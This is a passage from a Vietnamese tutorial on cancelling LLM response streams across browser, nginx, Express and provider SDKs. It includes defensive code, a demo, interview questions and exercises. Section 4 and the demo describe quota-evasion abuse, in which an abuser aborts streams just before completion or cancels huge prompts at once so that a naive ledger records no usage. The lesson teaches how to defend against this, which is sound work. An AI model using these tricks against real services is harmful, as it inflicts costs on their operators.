<div class="pitfall co-tieu-de"><p><strong>Bẫy — nghĩ "vòng <code>for await</code> chạy xong không văng lỗi nghĩa là LLM đã trả lời đủ".</strong> Với <code>openai</code> v5 (và <code>anthropic.messages.create({ stream: true })</code>), huỷ giữa chừng làm vòng lặp thoát <em>im ắng</em>. Nếu quên kiểm tra <code>combinedSignal.aborted</code> ngay sau vòng lặp, code của bạn sẽ gửi nhầm <code>event: done</code>, lưu câu trả lời cụt lủn vào PostgreSQL với nhãn <code>completed</code>, và quên báo <code>STREAM_TIMEOUT</code> khi hết giờ cứng!</p></div>

<h3>4. "Nếu… thì sao?", góc kẻ xấu và bốn tầng phòng thủ chống đốt tiền bằng huỷ stream</h3>
<p>Trước khi đưa tính năng huỷ stream lên production, hãy tự hỏi bốn câu "Nếu… thì sao?" — trong đó ý 2 và ý 3 minh hoạ các kiểu lạm dụng thuộc nhóm <strong>OWASP Top 10 for LLM Applications (LLM10 — Unbounded Consumption / Tiêu thụ tài nguyên không giới hạn, thường gọi là Denial of Wallet)</strong> (lưu ý: hai tên gọi <em>"Cancel-to-Bypass-Quota"</em> và <em>"Prefill-and-Drop"</em> dưới đây là tên mô tả do bài đặt cho dễ nhớ, không phải tên mục con chính thức của OWASP):</p>
<div class="callout warn"><p><strong>Dạng sự cố thực tế &amp; bài học vận hành:</strong> Trong vận hành ứng dụng LLM, dạng sự cố hoá đơn API bùng nổ (Denial of Wallet) xảy ra liên tục mỗi khi hệ thống thiếu trần chi tiêu cứng, thiếu hạn mức theo người dùng hoặc bỏ sót lượt bị huỷ trong sổ hạch toán. Ngay trên <strong>cuongthai.com</strong> từng có hai bài học thật buộc phải dựng chốt chặn: trước đây chỉ quên một biến môi trường là tác vụ AI chạy nền tự sinh bài và tự tính tiền mỗi sáng, và từng có một model (sau đó đã loại) không tôn trọng <code>max_tokens</code>, trả dài gấp hàng chục lần — vì vậy cuongthai.com đặt mặc định <strong>TẮT</strong> mọi việc AI chạy nền, luôn có trần token người/ngày mặc định kể cả khi quên đặt biến môi trường, và ghép với trần tiền theo ngày hai mức (mức mềm cắt việc chạy nền, mức cứng cắt tất cả).</p></div>
<ol>
<li><strong>Nếu ai đó bật <code>proxy_ignore_client_abort on;</code> trong nginx thì sao?</strong> Khi chỉ thị này bật, nginx cố tình giấu việc người dùng đã đóng tab và giữ nguyên kết nối tới Express tới lúc xong. Với tệp tĩnh điều đó có thể hợp lý, nhưng với streaming LLM nó cắt đứt hoàn toàn Chặng 2 và biến mọi tab bị đóng thành zombie stream. Luôn giữ <code>proxy_ignore_client_abort off;</code> (mặc định của nginx; xem thêm <a href="/courses/nginx/learn?lessonSlug=nginx-3-3-dem-va-luong-chay">Nginx — Bài 3.3</a>) trên mọi route AI.</li>
<li><strong>Nếu kẻ xấu lợi dụng nút Dừng để xài AI miễn phí (kiểu lạm dụng bài đặt tên là "Cancel-to-Bypass-Quota" — Huỷ để trốn hạn mức, thuộc nhóm OWASP LLM10) thì sao?</strong> Giả sử bạn cấp mỗi sinh viên hạn mức 50.000 token/ngày, và code chỉ cộng token vào bảng hạn mức khi nhận được khung <code>usage</code> cuối ở nhánh <code>event: done</code>. Kẻ xấu viết một đoạn script Node ngắn: cứ mở stream, đọc phần lớn câu trả lời rồi gọi <code>abort()</code> ngay trước khi có <code>event: done</code>. Nhà cung cấp thường vẫn tính tiền phần input đã prefill và phần output đã sinh, còn bảng hạn mức trên web của bạn cứ đứng im ở <strong>0 token mãi mãi</strong>!</li>
<li><strong>Nếu kẻ xấu nhồi prompt khổng lồ rồi huỷ ngay sau 10 ms (kiểu lạm dụng bài đặt tên là "Prefill-and-Drop" — Bắt đọc đề rồi bỏ chạy, cũng thuộc OWASP LLM10) thì sao?</strong> Vì phần input đã prefill thường vẫn bị tính phí dù output bằng 0 (chính sách cụ thể tuỳ nhà cung cấp, hãy đọc trang giá và billing của họ), một vòng lặp mở rồi huỷ 200 lượt với prompt siêu dài vẫn đốt cạn ngân sách trừ khi bạn kiểm tra và tạm tính trước input token <em>trước</em> khi gọi LLM (kèm giới hạn số câu hỏi/phút và câu hỏi/ngày theo tài khoản và IP như cuongthai.com đang áp dụng).</li>
<li><strong>Nếu người dùng bấm Dừng giữa câu, có nên lưu phần chữ dang dở vào lịch sử PostgreSQL không?</strong> Với chat văn bản thông thường, nên lưu phần chữ đã hiện kèm cột trạng thái tường minh <code>status = 'cancelled'</code> để khi người dùng F5 tải lại trang, giao diện vẫn khớp những gì họ vừa đọc. Quan trọng hơn là <strong>hệ quả cho lượt hỏi kế tiếp</strong> khi bạn gửi lịch sử hội thoại lại cho model: Anthropic yêu cầu các vai <code>user</code> / <code>assistant</code> xen kẽ nhau (và một tin nhắn <code>assistant</code> cắt cụt ở cuối chuỗi sẽ làm model hiểu là gợi ý prefill để viết tiếp), nên khi dựng lịch sử cho lượt sau hãy gắn thêm nhãn rõ ràng (như <code>[người dùng đã dừng tạo]</code>) hoặc bỏ phần văn bản cụt đó. Riêng với <em>JSON có cấu trúc</em> hoặc <em>lệnh gọi tool</em> (Chương 4–5), <strong>bỏ hẳn cả lượt dở dang</strong> — không được lưu một khối <code>tool_use</code> cụt vì lượt kế tiếp sẽ thiếu <code>tool_result</code> tương ứng (và phía OpenAI cũng sẽ lỗi nếu có <code>tool_calls</code> mà thiếu tin nhắn <code>tool</code> khớp <code>tool_call_id</code>). (Ta sẽ thiết kế bảng PostgreSQL đầy đủ ở <a href="/courses/llm-apps/learn?lessonSlug=llm-8-3-luu-lich-su">Bài 8.3</a>.)</li>
</ol>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Tầng 1 · Cửa kiểm trước stream</span><span class="lz-v">Xác thực người dùng, khoá giới hạn số stream đồng thời/người (vd tối đa 1 stream đang chạy) và tạm tính trước input token TRƯỚC khi gọi LLM.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 2 · Dẫn truyền huỷ xuyên suốt</span><span class="lz-v">Giữ nginx <code>proxy_ignore_client_abort off</code>, nối <code>res.on('close')</code> của Express vào <code>AbortSignal.any([client, timeout, shutdown])</code>.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 3 · Sổ hạn mức biết tính cả lượt huỷ</span><span class="lz-v">Trong <code>finally</code>, luôn ghi số <code>usage</code> thật nếu xong HOẶC <code>estimateTokens(partialOutput)</code> nếu bị huỷ — không bao giờ để lượt huỷ ghi 0 token.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 4 · Dọn dẹp không rò rỉ</span><span class="lz-v">Chỉ chạy timer heartbeat gửi <code>: ping</code> khi stream còn sống và <strong>bắt buộc gọi <code>clearInterval(heartbeat)</code> trong <code>finally</code></strong> để không rò rỉ timer ghi vào socket đã đóng; đồng thời trả lại slot đồng thời, đóng SSE và gắn nhãn <code>status='cancelled'</code> nếu lưu câu trả lời dang dở.</span></div>
</div>

<h4>Chạy thử từng bước 4: Chặn đứng đòn tấn công "Huỷ sau 10 chunk, trước khi có <code>done</code>" để trốn hạn mức</h4>
<p>Trong <code>chay/llm-3-4-huy-stream/04-phong-thu-huy-de-tron-han-muc.mjs</code>, một kẻ xấu bắn 5 request liên tiếp vào hệ thống có trần ngày <code>120</code> token, mỗi lần đọc đúng 10 chunk rồi gọi <code>abort()</code> ngay trước khi có <code>done</code>. Hãy xem sự khác biệt giữa sổ hạn mức có lỗ hổng (chỉ cộng ở nhánh <code>done</code>) và sổ phòng thủ (tạm tính input trước + cộng ước lượng output đã phát và nhả slot đồng thời ngay trong <code>finally</code>):</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-4-huy-stream/04-phong-thu-huy-de-tron-han-muc.mjs (trích: hạch toán phòng thủ trong finally)</span>
  <span class="tok-comment">// Giữ chỗ slot đồng thời + hạch toán trước phần input ngay trước khi gọi LLM (vì phần input đã prefill thường vẫn bị tính phí)</span>
  safeLedger.activeSlots.set(userId, (safeLedger.activeSlots.get(userId) ?? 0) + 1);
  safeLedger.usedByUser.set(userId, currentUsed + estimatedInput);

  const upstreamAbort = new AbortController();
  res.on('close', () =&gt; {
    if (!res.writableEnded) upstreamAbort.abort();
  });

  let partialOutput = '';
  let providerUsage = null;
  try {
    const stream = await openai.chat.completions.create(
      { model: 'MODEL_CHAT', stream: true, stream_options: { include_usage: true }, messages: [{ role: 'user', content: message }] },
      { signal: upstreamAbort.signal },
    );
    for await (const chunk of stream) {
      if (upstreamAbort.signal.aborted) break;
      const text = chunk.choices?.[0]?.delta?.content;
      if (text) { partialOutput += text; sendSse(res, 'delta', { text }); }
      if (chunk.usage) providerUsage = chunk.usage;
    }
    if (!upstreamAbort.signal.aborted) sendSse(res, 'done', { usage: providerUsage });
    else safeLedger.cancelledRequests++;
  } catch (err) {
    <span class="tok-comment">// Bắt cả trường hợp client cắt ngay pha prefill (trước khi nhận header từ LLM ⇒ create() ném APIUserAbortError)</span>
    if (upstreamAbort.signal.aborted) {
      safeLedger.cancelledRequests++;
    } else {
      sendSse(res, 'error', { code: 'UPSTREAM_ERROR', message: err.message });
    }
  } finally {
    <span class="tok-comment">// Luôn cộng phần output đã sinh (0 nếu huỷ trước token đầu tiên, không tính khống 1 token)</span>
    const outputToBill =
      providerUsage?.completion_tokens ?? (partialOutput.length ? estimateTokens(partialOutput) : 0);
    const inputDelta = providerUsage ? providerUsage.prompt_tokens - estimatedInput : 0;
    const latest = safeLedger.usedByUser.get(userId) ?? 0;
    safeLedger.usedByUser.set(userId, Math.max(0, latest + inputDelta + outputToBill));

    <span class="tok-comment">// Luôn trả slot đồng thời trong finally để lượt huỷ không bao giờ khoá kẹt người dùng</span>
    safeLedger.activeSlots.set(userId, Math.max(0, (safeLedger.activeSlots.get(userId) ?? 1) - 1));
    if (!res.writableEnded) res.end();
  }</code></pre>

<pre><code class="language-bash">node chay/llm-3-4-huy-stream/04-phong-thu-huy-de-tron-han-muc.mjs</code></pre>
<div class="out">=== Demo 4: Tấn công "Huỷ sau 10 chunk trước done để trốn hạn mức" (trần ngày = 120 token) ===
[Lỗ hổng - chỉ ghi ở done] rút được=50 chunks (240 ký tự) | sổ ghi=0/120 tok | bị chặn=0/5 | #1:HTTP_200(cắt@10ch), #2:HTTP_200(cắt@10ch), #3:HTTP_200(cắt@10ch), #4:HTTP_200(cắt@10ch), #5:HTTP_200(cắt@10ch)
[Phòng thủ - ghi trong finally] rút được=30 chunks (144 ký tự) | sổ ghi=102/120 tok | bị chặn=2/5 | activeSlotsAfter=0 | #1:HTTP_200(cắt@10ch), #2:HTTP_200(cắt@10ch), #3:HTTP_200(cắt@10ch), #4:HTTP_429(DAILY_QUOTA_EXCEEDED), #5:HTTP_429(DAILY_QUOTA_EXCEEDED)</div>

<p>Bằng chứng rõ mười mươi: với endpoint lỗ hổng, kẻ xấu rút sạch <code>50 chunks</code> qua cả 5 lượt trong khi sổ hạn mức đứng yên ở <code>0/120 tok</code> (<code>bị chặn=0/5</code>). Với endpoint phòng thủ, từng lượt huỷ đều bị ghi sổ đầy đủ cả input lẫn phần output đã phát, chạm trần HTTP <code>429 DAILY_QUOTA_EXCEEDED</code> ngay từ lượt #4, và trả về <code>activeSlotsAfter=0</code> gọn gàng.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — quên nhả slot đồng thời (concurrency slot / lock) khi luồng bị huỷ.</strong> Nếu bạn tăng biến đếm <code>activeStreams</code> trong Redis hoặc RAM trước khi stream, nhưng chỉ giảm nó sau dòng <code>event: done</code> thay vì đặt trong <code>finally</code>, thì chỉ cần sinh viên bấm nút Dừng MỘT lần là tự khoá cứng tài khoản mình với lỗi <code>429 CONCURRENT_STREAM_LIMIT</code> cho tới khi máy chủ khởi động lại hoặc khoá hết hạn TTL!</p></div>

<h3>5. Ở công ty làm thế nào</h3>
<ul>
<li><strong>Gói chung một hàm tiện ích huỷ stream cho mọi route AI:</strong> Nhóm backend gom <code>res.on('close')</code>, <code>AbortSignal.timeout(maxMs)</code> và tín hiệu tắt máy <code>SIGTERM</code> vào một hàm dùng chung như <code>createStreamSignal(res, { maxMs })</code> để không ai trong team quên nối Chặng 2 hoặc gõ nhầm <code>req.on('close')</code>.</li>
<li><strong>Soát cấu hình nginx và cổng AI song song với soát code:</strong> Đi kèm việc tắt buffer ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Bài 3.3</a>, đội hạ tầng luôn kiểm tra <code>proxy_ignore_client_abort off;</code> trên block <code>location /api/ai/</code> và đặt <code>proxy_read_timeout</code> (chỉ đo khoảng lặng tối đa giữa hai lần đọc liên tiếp từ Express, không đo tổng thời lượng stream) đủ lớn cho khoảng chờ prefill và lớn hơn chu kỳ heartbeat <code>: ping</code>.</li>
<li><strong>Theo dõi tỉ lệ bấm Dừng như chỉ số chất lượng prompt và sản phẩm:</strong> Ghi log có cấu trúc gồm <code>status</code>, <code>cancelReason</code>, <code>deltasSent</code>, <code>usageSource</code>, <code>durationMs</code> (tuyệt đối không log nguyên văn câu hỏi nhạy cảm hay dữ liệu cá nhân PII). Nếu bỗng dưng tỉ lệ người dùng bấm Dừng sau 3 giây tăng vọt, đó là tín hiệu sớm cho thấy system prompt của bạn đang viết quá dài dòng hoặc model mới đổi đang trả lời sai ý!</li>
<li><strong>Hạch toán chi phí an toàn ngay cả khi huỷ:</strong> Không bao giờ chỉ dựa vào khung <code>usage</code> từ nhà cung cấp để chặn trần ngày (nhớ bài học thực tế của cuongthai.com: số ghi sổ là ước lượng dùng để bắt bất thường và chặn trần cứng; ta sẽ đi sâu công thức đếm token và đặt trần chi phí ở <a href="/courses/llm-apps/learn?lessonSlug=llm-6-2-uoc-luong-chi-phi">Bài 6.2</a>).</li>
<li><strong>Liên hệ sang nhánh Python / FastAPI:</strong> Khi xây phiên bản Python ở <a href="/courses/llm-apps/learn?lessonSlug=llm-9-1-backend-fastapi">Bài 9.1</a> (và sau này học sâu ở <a href="/courses/fastapi">khoá FastAPI</a>), <code>StreamingResponse</code> của FastAPI kiểm tra <code>await request.is_disconnected()</code> bên trong <code>async def</code> generator rồi đóng luồng <code>httpx</code> / SDK ở nhánh <code>finally</code> — đúng cùng nguyên lý hai chặng đó! Bạn cũng có thể ôn thêm cơ chế stream gốc của Node ở <a href="/courses/nodejs/learn?lessonSlug=nodejs-3-3-stream">Node.js — Bài 3.3</a>.</li>
</ul>

<p>Dưới đây là khối cấu hình nginx thực chiến và đoạn khởi tạo Express production nối khoá thật qua <code>process.env</code> (không bao giờ viết cứng khoá API vào mã nguồn). <em>(Hai đoạn này không chạy trong bài — cần tiến trình nginx thật và khoá API thật của nhà cung cấp; hành vi dẫn truyền tín hiệu huỷ tương đương đã chạy đo thật ở Demo 1 và Demo 3 phía trên.)</em></p>

<pre><code class="language-text"># Minh hoạ cấu hình nginx cho route AI streaming (không chạy trong sandbox)
location /api/ai/ {
    proxy_pass http://express_backend:4000;
    proxy_http_version 1.1;
    proxy_set_header Connection "";

    proxy_buffering off;               # Bài 3.3: không gom đệm SSE
    gzip off;                          # Bài 3.3: không nén luồng SSE
    proxy_ignore_client_abort off;     # Bài 3.4: BẮT BUỘC giữ off để tín hiệu cắt tới được Express!
    proxy_read_timeout 100s;           # Khoảng lặng tối đa giữa 2 lần đọc (không phải tổng thời lượng); ghép với : ping để tránh Cloudflare 524
}</code></pre>

<pre><code class="language-javascript"><span class="tok-comment">// Minh hoạ cấu hình Express production với khoá thật từ process.env (không chạy trong bài)</span>
import OpenAI from 'openai';

const openai = new OpenAI({
  apiKey: process.env.OPENAI_API_KEY,           <span class="tok-comment">// Tuyệt đối không đưa ra frontend</span>
  baseURL: process.env.LLM_GATEWAY_BASE_URL,    <span class="tok-comment">// Tuỳ chọn nếu đi qua cổng gateway chung</span>
  maxRetries: 0,                                <span class="tok-comment">// Không tự động gọi lại bừa bãi với luồng đã bị huỷ</span>
});
const MODEL_CHAT = process.env.LLM_MODEL_CHAT;  <span class="tok-comment">// Ánh xạ "việc -&gt; model" qua biến môi trường</span>

const serverShutdown = new AbortController();
process.on('SIGTERM', () =&gt; serverShutdown.abort(new Error('SERVER_SHUTDOWN')));

function createStreamSignal(res, maxMs = 90_000) {
  const clientAbort = new AbortController();
  const onClose = () =&gt; {
    if (!res.writableEnded) clientAbort.abort(new Error('CLIENT_DISCONNECTED'));
  };
  res.on('close', onClose);
  const timeoutSignal = AbortSignal.timeout(maxMs);
  const signal = AbortSignal.any([clientAbort.signal, timeoutSignal, serverShutdown.signal]);
  return {
    signal,
    clientAbort,
    timeoutSignal,
    cleanup: () =&gt; res.off('close', onClose),
  };
}</code></pre>

<h3>6. Phỏng vấn viên sẽ hỏi</h3>
<ol>
<li><strong>[Intern / Fresher] "Trong app chat React, người dùng bấm nút Dừng và em gọi <code>controller.abort()</code> cho <code>fetch</code>. Làm vậy đã ngừng tính tiền phía OpenAI hoặc Anthropic chưa?"</strong>
  <ul>
  <li><strong>Câu trả lời mẫu:</strong> Chưa ạ. Gọi <code>abort()</code> ở trình duyệt chỉ cắt Chặng 1 (Trình duyệt ↔ Backend). Nếu backend Express không lắng nghe <code>res.on('close')</code> (kiểm tra <code>!res.writableEnded</code>) để kích hoạt một <code>AbortController</code> phía server truyền qua <code>{ signal }</code> vào SDK LLM, thì backend vẫn tiếp tục kéo hết câu trả lời như một zombie stream và vẫn bị tính tiền toàn bộ output token còn lại.</li>
  <li><strong>Câu hỏi đào sâu "vì sao":</strong> "Nếu em cắt luôn Chặng 2 ngay sau token số 10 thì có phải mình trả 0 đồng không?" → Không: thường bạn vẫn bị tính tiền phần input đã prefill và các output token đã sinh tới lúc nhà cung cấp nhận ra kết nối TCP đóng (cộng thêm vài token đang trên đường truyền; chính sách cụ thể tuỳ nhà cung cấp, hãy đọc trang giá và billing của họ). Việc huỷ giúp tiết kiệm phần chưa sinh phía sau (như Demo 1: dừng ở 5/105 chunk).</li>
  <li><strong>Lỗi trả lời hay gặp:</strong> Tưởng <code>AbortController</code> ở frontend tự động huỷ luôn lời gọi API trên server, hoặc cho rằng huỷ giữa chừng sẽ tự động miễn phí phần input đã prefill và output đã sinh.</li>
  </ul>
</li>
<li><strong>[Fresher / 1 năm] "Em gắn <code>req.on('close', () =&gt; upstreamAbort.abort())</code> vào route <code>POST /api/chat/stream</code> có dùng <code>express.json()</code>, thế là stream vừa mở đã bị huỷ ngay. Vì sao?"</strong>
  <ul>
  <li><strong>Câu trả lời mẫu:</strong> Trong Node.js hiện đại, <code>req</code> là luồng đọc phần thân request. Middleware <code>express.json()</code> đã đọc hết JSON body trước khi hàm route chạy, nên <code>req</code> phát sự kiện <code>'close'</code> ngay khi body đọc xong — dù client vẫn đang nối mạng chờ nhận SSE. Ta phải lắng nghe <code>res.on('close')</code> kèm điều kiện <code>if (!res.writableEnded)</code> để phân biệt chính xác việc client cắt ngang với việc server tự gọi <code>res.end()</code> xong xuôi.</li>
  <li><strong>Câu hỏi đào sâu "vì sao":</strong> "Sau khi em truyền <code>{ signal }</code> vào <code>openai.chat.completions.create({ stream: true })</code>, sao client ngắt kết nối giữa chừng mà khối <code>catch</code> của em không hề chạy?" → Vì SDK OpenAI bắt <code>isAbortError</code> bên trong iterator và thoát êm không ném lỗi. Phải kiểm tra tường minh <code>signal.aborted</code> ngay sau vòng <code>for await</code>.</li>
  <li><strong>Lỗi trả lời hay gặp:</strong> Dùng thuộc tính cũ <code>req.aborted</code> đã bị loại bỏ dần (deprecated từ Node 17; chỉ theo dõi việc huỷ luồng đọc request nên không tin cậy để bắt đứt SSE sau khi đọc xong body), hoặc chỉ đặt logic dọn dẹp khi huỷ trong <code>catch</code> khiến bỏ sót trường hợp thoát êm của OpenAI.</li>
  </ul>
</li>
<li><strong>[1–2 năm] "Khi người dùng huỷ stream giữa chừng, nhà cung cấp không gửi khung chốt output <code>usage</code> cuối (OpenAI không gửi chunk usage cuối trước <code>[DONE]</code>; Anthropic không tới <code>message_delta</code>). Em bảo vệ trần token hằng ngày bằng cách nào và lưu gì vào PostgreSQL?"</strong>
  <ul>
  <li><strong>Câu trả lời mẫu:</strong> Không bao giờ chỉ cộng hạn mức ở nhánh <code>event: done</code> — nếu không kẻ xấu sẽ khai thác kiểu trốn hạn mức mà bài gọi là Cancel-to-Bypass-Quota (thuộc nhóm OWASP LLM10 Unbounded Consumption / Denial of Wallet). Em tạm kiểm tra và ghi trước phần input token ước lượng trước khi gọi LLM, rồi trong khối <code>finally</code> luôn hạch toán số thật nếu có (riêng Anthropic có sẵn <code>input_tokens</code> ở <code>message_start</code>) hoặc số token ước lượng từ phần output đã phát (<code>usageSource: 'estimated_on_cancel'</code>), đồng thời nhả slot đồng thời. Với PostgreSQL, chat văn bản thường thì lưu phần chữ dang dở kèm <code>status = 'cancelled'</code>, và khi dựng lịch sử cho lượt sau thì gắn thêm nhãn hoặc bỏ phần cụt (để không làm lệch role xen kẽ hay khiến model viết tiếp theo kiểu prefill); còn JSON có cấu trúc hoặc <code>tool_use</code> / <code>tool_calls</code> dở dang thì bỏ hẳn cả lượt để không thiếu <code>tool_result</code> / <code>tool_call_id</code> tương ứng.</li>
  <li><strong>Câu hỏi đào sâu "vì sao":</strong> "Nếu người dùng gửi câu hỏi thứ hai khi câu thứ nhất chưa kịp chạy xong thì sao?" → Phía client gọi <code>abort()</code> lượt 1 và tăng biến đếm <code>turnId</code> để chữ không trộn lẫn; phía backend khoá giới hạn đồng thời hoặc huỷ gọn lượt trước đó của cùng người dùng.</li>
  <li><strong>Lỗi trả lời hay gặp:</strong> Ghi 0 token khi stream bị huỷ, hoặc quên giảm biến đếm slot đồng thời trong <code>finally</code> làm kẹt tài khoản người dùng.</li>
  </ul>
</li>
<li><strong>[3+ năm / Senior] "Hệ thống chạy sau Cloudflare và nginx; người dùng bấm Dừng trên React thấy UI dừng êm, nhưng bảng thống kê nhà cung cấp LLM vẫn thấy các lượt 1.500 token chạy hết sau đó vài giây. Em khoanh vùng và sửa từng chặng thế nào?"</strong>
  <ul>
  <li><strong>Câu trả lời mẫu:</strong> Kiểm tra tuần tự từng chặng: (1) DevTools Network trình duyệt — xác nhận request <code>POST /api/chat/stream</code> chuyển sang trạng thái <code>canceled</code> ngay và <code>reader.cancel()</code> đã chạy; (2) Cấu hình nginx — kiểm tra xem có ai lỡ bật <code>proxy_ignore_client_abort on;</code> làm nginx giấu sự kiện ngắt khỏi Express không, cùng với <code>proxy_buffering off;</code>; (3) Log Express — kiểm xem <code>res.on('close')</code> có nổ với <code>!res.writableEnded</code> và kích <code>AbortSignal.any([client, timeout, shutdown])</code> không; (4) Tầng SDK / gateway — xác nhận <code>{ signal }</code> truyền đúng ở tham số thứ 2 và cổng gateway trung gian (nếu có) cũng truyền tiếp việc huỷ; (5) Deploy không mất kiểm soát — nối thêm <code>SIGTERM</code> vào <code>AbortSignal.any</code> để tráo container không bỏ rơi stream.</li>
  <li><strong>Câu hỏi đào sâu "vì sao":</strong> "Cloudflare hoặc HTTP/2 có thể làm trễ tín hiệu ngắt kết nối một chút không?" → Có thể, nên ngoài tín hiệu ngắt từ client, backend luôn ghép thêm <code>AbortSignal.timeout</code> làm trần thời gian cứng và gửi khung giữ nhịp <code>: ping</code> định kỳ (ghi xuống socket đã đứt giúp tầng mạng phát hiện sớm hơn — nhưng chỉ chạy heartbeat khi stream còn sống và <strong>bắt buộc gọi <code>clearInterval</code> trong <code>finally</code></strong> để không rò rỉ timer).</li>
  <li><strong>Lỗi trả lời hay gặp:</strong> Chỉ nhìn code React mà bỏ qua cấu hình <code>proxy_ignore_client_abort</code> của nginx hoặc không kiểm tra xem tín hiệu <code>signal</code> có thật sự tới được lời gọi SDK phía sau không.</li>
  </ul>
</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
<li>Chạy lần lượt cả 4 demo trong <code>chay/llm-3-4-huy-stream/</code> (<code>01-zombie-stream-vs-huy-xuyen-suot.mjs</code>, <code>02-client-abort-cac-pha-va-giu-text.mjs</code>, <code>03-bay-req-close-va-huy-hai-sdk.mjs</code>, <code>04-phong-thu-huy-de-tron-han-muc.mjs</code>) và đối chiếu từng dòng kết quả trên máy bạn.</li>
<li>Tạo một bản sao của <code>chay/llm-3-4-huy-stream/01-zombie-stream-vs-huy-xuyen-suot.mjs</code>, đổi <code>stopAfterDeltas</code> từ <code>5</code> thành <code>20</code> rồi chạy lại để quan sát <code>backendRead</code> và tỉ lệ tiết kiệm chunk thay đổi ra sao giữa <code>/api/chat/naive</code> và <code>/api/chat/cancellable</code>.</li>
<li>Tạo một bản sao của <code>chay/llm-3-4-huy-stream/03-bay-req-close-va-huy-hai-sdk.mjs</code>, thử kích hoạt <code>shutdownAbort.abort(new Error('SIGTERM'))</code> sau 100 ms khi stream đang chạy và xác nhận <code>combinedSignal</code> cắt ngay lời gọi LLM với <code>llm.huy=true</code>, sổ audit ghi <code>status=shutdown reason=SERVER_SHUTDOWN</code>, và client nhận được <code>clientErr=SERVER_SHUTDOWN</code>.</li>
<li>Tạo một bản sao của <code>chay/llm-3-4-huy-stream/04-phong-thu-huy-de-tron-han-muc.mjs</code>, siết <code>DAILY_TOKEN_CAP</code> xuống còn <code>70</code> và kiểm tra xem tới request thứ mấy thì bị chặn bằng HTTP <code>429 DAILY_QUOTA_EXCEEDED</code> trong khi <code>activeSlotsAfter</code> vẫn bằng <code>0</code>.</li>
</ol>
<p><strong>Đạt khi:</strong> Các bản sửa chạy trọn vẹn không bị treo tiến trình, <code>llm.huy</code> là <code>true</code> ở mọi lượt bị huỷ/tắt máy, <code>activeSlotsAfter</code> luôn về <code>0</code> sau mỗi đợt chạy, và bạn tự giải thích rành mạch được vì sao <code>req.on('close')</code> hỏng trên route <code>POST</code> có <code>express.json()</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Zombie stream (luồng xác sống)</span><span class="v">Luồng gọi LLM phía backend vẫn tiếp tục chạy và đốt tiền token dù người dùng đã bấm Dừng hoặc đóng tab trình duyệt.</span></div>
<div class="kv"><span class="k">Prefill &amp; TTFT (pha đọc đề &amp; thời gian tới token đầu)</span><span class="v">Prefill là pha model đọc toàn bộ input trước khi sinh token đầu tiên; TTFT (Time To First Token, xem lại <a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">Bài 3.1</a>) là khoảng chờ cho tới khi token đầu đó xuất hiện.</span></div>
<div class="kv"><span class="k">Two-leg cancellation (huỷ hai chặng)</span><span class="v">Dẫn truyền tín hiệu huỷ đủ cả Chặng 1 (Trình duyệt → Backend bằng <code>AbortController</code> client) và Chặng 2 (Backend → Nhà cung cấp LLM qua <code>res.on('close')</code> + <code>AbortController</code> server).</span></div>
<div class="kv"><span class="k"><code>writableEnded</code> vs <code>writableFinished</code> &amp; <code>premature</code></span><span class="v"><code>res.writableEnded</code> thành <code>true</code> ngay khi code đã gọi <code>res.end()</code>, còn <code>res.writableFinished</code> chỉ thành <code>true</code> sau khi dữ liệu đã xả (flush) xong xuống hệ điều hành; nếu <code>res.on('close')</code> nổ khi <code>writableEnded</code> vẫn là <code>false</code>, đó là ngắt kết nối sớm bất thường (<code>premature</code>).</span></div>
<div class="kv"><span class="k"><code>AbortSignal.any()</code> (gộp tín hiệu huỷ)</span><span class="v">API chuẩn có sẵn trong Node/trình duyệt giúp gom nhiều tín hiệu huỷ (client ngắt, hết giờ cứng, <code>SIGTERM</code> tắt máy) thành một <code>signal</code> duy nhất truyền vào SDK.</span></div>
<div class="kv"><span class="k">Silent abort exit (thoát êm khi huỷ)</span><span class="v">Hành vi của SDK OpenAI khiến vòng <code>for await</code> thoát êm không ném lỗi khi bị huỷ giữa stream, buộc code phải kiểm tra <code>signal.aborted</code> tường minh.</span></div>
<div class="kv"><span class="k">Cancel-to-Bypass-Quota (tên đặt trong bài — huỷ để trốn hạn mức)</span><span class="v">Tên mô tả do bài đặt cho một kiểu lạm dụng thuộc nhóm OWASP LLM10 (Unbounded Consumption / Denial of Wallet): kẻ xấu huỷ stream ngay trước <code>event: done</code> để đánh lừa sổ hạn mức chỉ tính tiền khi có khung <code>usage</code> cuối.</span></div>
<div class="kv"><span class="k"><code>proxy_ignore_client_abort</code></span><span class="v">Chỉ thị nginx BẮT BUỘC giữ ở mức <code>off</code> trên các route AI streaming để tín hiệu đóng kết nối từ trình duyệt truyền xuống được tới Express.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Gọi <code>controller.abort()</code> trên trình duyệt mới chỉ cắt Chặng 1 (Trình duyệt ↔ Backend); nếu backend không nối tín hiệu đi tiếp, Express sẽ chạy <strong>zombie stream</strong> tới tận lúc xong và đốt sạch token thừa.</li>
<li>Ở phía client, lưu <code>AbortController</code> vào <code>useRef</code> (kèm dọn dẹp khi unmount), chống trộn chữ giữa hai lượt bằng bộ đếm <code>turnId</code>, giữ nguyên phần chữ đã nhận ở trạng thái <code>stopped</code>, và không bao giờ hiện lỗi đỏ hay tự động thử lại khi <code>controller.signal.aborted</code> là <code>true</code>.</li>
<li>Trên route <code>POST</code> Express có dùng <code>express.json()</code>, <strong>tuyệt đối không</strong> gắn huỷ vào <code>req.on('close')</code> — hãy lắng nghe <code>res.on('close')</code> kết hợp kiểm tra <code>!res.writableEnded</code>.</li>
<li>Gộp cả ba nguồn huỷ — client ngắt, hết giờ cứng (<code>AbortSignal.timeout</code>) và tắt máy khi deploy (<code>SIGTERM</code>) — bằng <code>AbortSignal.any()</code> rồi truyền xuống SDK OpenAI hoặc Anthropic.</li>
<li>Luôn kiểm tra <code>signal.aborted</code> sau vòng <code>for await</code> vì SDK OpenAI thoát êm không ném lỗi khi bị huỷ giữa stream (khác với <code>messages.stream()</code> của Anthropic vốn ném <code>APIUserAbortError</code>).</li>
